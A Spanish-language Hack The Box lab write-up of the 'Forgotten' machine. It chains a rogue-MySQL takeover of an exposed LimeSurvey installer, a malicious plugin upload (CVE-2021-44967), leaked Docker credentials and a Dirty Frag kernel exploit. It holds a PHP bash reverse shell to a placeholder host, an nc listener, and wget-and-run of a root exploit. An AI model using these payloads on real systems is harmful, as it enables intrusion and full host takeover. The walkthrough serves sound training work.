---
title: "HTB Forgotten - Write-Up"
date: 2026-12-01
categories: [Hack The Box]
tags: [limesurvey, rogue-mysql, cve-2021-44967, plugin-rce, docker-env-leak, dirty-frag, cve-2026-43284, cve-2026-43500, kernel-privesc]
---

Write-up de **Forgotten**, máquina Linux de Hack The Box. El camino: un instalador web de LimeSurvey expuesto que se puede secuestrar levantando un MySQL falso en el atacante ("Rogue MySQL") para quedarse con el panel de administrador, RCE autenticada subiendo un plugin malicioso (CVE-2021-44967), credenciales filtradas en variables de entorno de Docker para saltar al host, y escalada final a root con la cadena de kernel **Dirty Frag** (CVE-2026-43284 + CVE-2026-43500).

## Fase 1 — Reconocimiento

```bash
nmap -p- --open -sS --min-rate 4000 -vvv -n -Pn -T4 10.129.234.81 -oG allPorts
nmap -sVC -p22,80 -oN targeted 10.129.234.81
```

```
22/tcp open  ssh   OpenSSH 8.9p1 Ubuntu 3ubuntu0.13
80/tcp open  http  Apache httpd 2.4.56
|_http-title: 403 Forbidden
Service Info: Host: 172.17.0.2
```

Ambos servicios en versiones recientes y parcheadas — sin CVE trivial. El dato interesante es `Host: 172.17.0.2` en el `Service Info`: ese rango es el de Docker por defecto, así que la web probablemente corre dentro de un contenedor detrás de un proxy/Apache en el host.

```bash
curl -I http://10.129.234.81
# HTTP/1.1 403 Forbidden — sin Location, sin cookies: Apache corta antes de llegar a ningún backend
```

## Fase 2 — Fuzzing: instalador de LimeSurvey expuesto

```bash
feroxbuster -u http://10.129.234.81 -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php
```

```
/survey/index.php?r=installer/welcome   → Pre-installation check for LimeSurvey 6.3.7+231127
```

El asistente de instalación web de **LimeSurvey** sigue accesible. Esto es una mala configuración clásica: cualquiera sin autenticar puede (re)ejecutar el instalador.

![Pantalla de configuración de base de datos del instalador de LimeSurvey](/assets/images/tech-bites/forgotten/01-limesurvey-db-config.png)

## Fase 3 — Rogue MySQL: secuestrando la instalación

El instalador pide los datos de conexión a MySQL (host, usuario, contraseña, nombre de BD) para crear las tablas y, a continuación, un usuario administrador. En lugar de intentar adivinar las credenciales de la base de datos real de la víctima, se le hace apuntar a un MySQL controlado por el atacante:

```bash
docker run -d -p 0.0.0.0:3306:3306 --rm --name tmp-mysql -e MYSQL_ROOT_PASSWORD=password mysql:latest
ip a show tun0   # IP de la VPN de HTB, la que debe ver la víctima
```

En el formulario del instalador:

- **Database location**: la IP de `tun0` (nunca `localhost` — eso apuntaría al propio entorno de la víctima).
- **Database user / password**: `root` / `password`.
- **Database name**: cualquiera (se crea sola).

```
Database limesurvey has been successfully populated.
```

![Mensaje de éxito tras poblar la base de datos y paso de configuración del administrador](/assets/images/tech-bites/forgotten/02-limesurvey-admin-settings.png)

Al conectarse la víctima a la base de datos del atacante, todas las tablas (incluida la de usuarios administradores) se crean ahí: el instalador deja elegir usuario y contraseña del admin libremente.

![Instalación completada con éxito, credenciales de administrador mostradas](/assets/images/tech-bites/forgotten/03-limesurvey-install-success.png)

```bash
# login en el panel de la víctima con las credenciales recién creadas
```

![Panel de login de administración de LimeSurvey](/assets/images/tech-bites/forgotten/04-limesurvey-admin-login.png)

> **Importante:** mientras dure la explotación, el contenedor MySQL del atacante debe seguir vivo — es la base de datos real de la aplicación víctima en ese momento. Pararlo o borrarlo (`--rm` + `docker stop`) tira la app.

## Fase 4 — CVE-2021-44967: RCE autenticada vía subida de plugin

Ya con acceso de administrador, **CVE-2021-44967** es una RCE autenticada conocida en LimeSurvey 5.x/6.x: la subida e instalación de plugins (`Configuration → Plugins → Upload & Install`) no impide que el ZIP contenga código PHP arbitrario, que queda servido y ejecutable en el directorio de plugins.

```php
<?php system("bash -c 'bash -i >& /dev/tcp/TU_IP_TUN0/4444 0>&1'"); ?>
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<config>
    <metadata>
        <name>ExploitPlugin</name>
        <type>plugin</type>
        <author>test</author>
        <version>1.0</version>
        <license>GPL</license>
        <description>Test Plugin</description>
    </metadata>
    <compatibility>
        <version>6.3</version>
    </compatibility>
</config>
```

> **Nota:** `config.xml` necesita la etiqueta `<license>` — sin ella, LimeSurvey rechaza el plugin con `Missing tag license in metadata`.

```bash
zip exploit.zip rev-shell.php config.xml
nc -lvnp 4444
```

![Diálogo de subida de plugin ZIP en el panel de LimeSurvey](/assets/images/tech-bites/forgotten/05-plugin-upload-dialog.png)

![Selección del exploit.zip antes de instalarlo](/assets/images/tech-bites/forgotten/06-plugin-upload-exploit-zip.png)

![Confirmación de metadatos del plugin antes de instalarlo](/assets/images/tech-bites/forgotten/07-plugin-confirm-install.png)

Tras pulsar **Install** y activar el plugin en la lista:

![ExploitPlugin instalado y activo en la lista de plugins](/assets/images/tech-bites/forgotten/08-plugin-active-list.png)

```bash
curl http://10.129.234.81/survey/upload/plugins/ExploitPlugin/rev-shell.php
```

```
$ id
uid=... gid=... (usuario de servicio del contenedor)
```

Shell dentro del contenedor de LimeSurvey.

## Fase 5 — Credenciales filtradas en variables de entorno de Docker

```bash
env
```

```
LIMESURVEY_ADMIN=limesvc
LIMESURVEY_PASS=5W5HN4K4GCXf9E
```

Credenciales en texto plano, pensadas en origen para configurar la propia app vía entorno — un patrón típico de despliegue con Docker Compose. Reutilizadas contra SSH en el host principal (no en el contenedor):

```bash
ssh limesvc@10.129.234.81
# password: 5W5HN4K4GCXf9E
```

### Flag de usuario

```bash
cat ~/user.txt
```

## Fase 6 — Dirty Frag: escalada de kernel a root

```bash
sudo -l
# sin permisos relevantes

uname -r
# 6.8.0-1033-aws
```

LinPEAS marca directamente la cadena **Dirty Frag**:

```
CVE-2026-43284 (xfrm-ESP): loaded: xfrm_user
CVE-2026-43500 (rxrpc): autoloadable: rxrpc
```

Dos fallos de escritura en la caché de páginas del kernel (uno en el subsistema IPsec ESP, otro en RxRPC) que, encadenados, dan una escalada local determinista a root. La versión parcheada para la rama `linux-aws 6.8` es la `6.8.0-1057.60` — el kernel de la víctima (`1033`) es anterior y por tanto vulnerable.

El PoC público está en [V4bel/dirtyfrag](https://github.com/V4bel/dirtyfrag):

```bash
git clone https://github.com/V4bel/dirtyfrag.git && cd dirtyfrag
```

> **Descartado — compilar en Kali y ejecutar ahí:** el one-liner del propio repositorio (`gcc ... && ./exp`) está pensado para lanzarse ya dentro de la máquina objetivo. Ejecutado en Kali no hace nada útil, porque ahí ya se es root.

> **Descartado — transferir el binario compilado dinámicamente desde Kali:** `./exp: /lib/x86_64-linux-gnu/libc.so.6: version 'GLIBC_2.38' not found`. La glibc de Kali es más moderna que la de la víctima (Ubuntu con kernel `6.8.0-aws`), y el binario enlazado dinámicamente no es compatible.

La víctima no tiene `gcc`, así que no se puede compilar in situ. La solución es compilar en Kali con **enlazado estático**, eliminando la dependencia de la glibc del sistema:

```bash
gcc -O0 -Wall -o exp_static exp.c -lutil -static
```

```bash
# en Kali
python3 -m http.server 8080
# en la víctima
wget http://TU_IP_TUN0:8080/exp_static -O /tmp/exp
chmod +x /tmp/exp
/tmp/exp
```

### Flag de root

```bash
cat /root/root.txt
```

> **Nota de limpieza:** el propio autor del exploit advierte que contamina la page cache del kernel; tras usarlo, `echo 3 > /proc/sys/vm/drop_caches` o reiniciar deja el sistema en un estado limpio.

## Conclusión

Forgotten encadena un fallo de gestión de despliegue (instalador de LimeSurvey accesible, nunca bloqueado tras la instalación real) con una técnica elegante de apropiación — el Rogue MySQL — que convierte "no sé las credenciales de tu base de datos" en "no las necesito, usa la mía". A partir de ahí, una CVE pública de subida de plugins da RCE, unas variables de entorno de Docker filtran el salto al host, y el cierre es una vulnerabilidad de kernel muy reciente, con el detalle práctico de que el entorno (glibc distinta, sin `gcc` en la víctima) obliga a resolver el despliegue del exploit con una compilación estática.
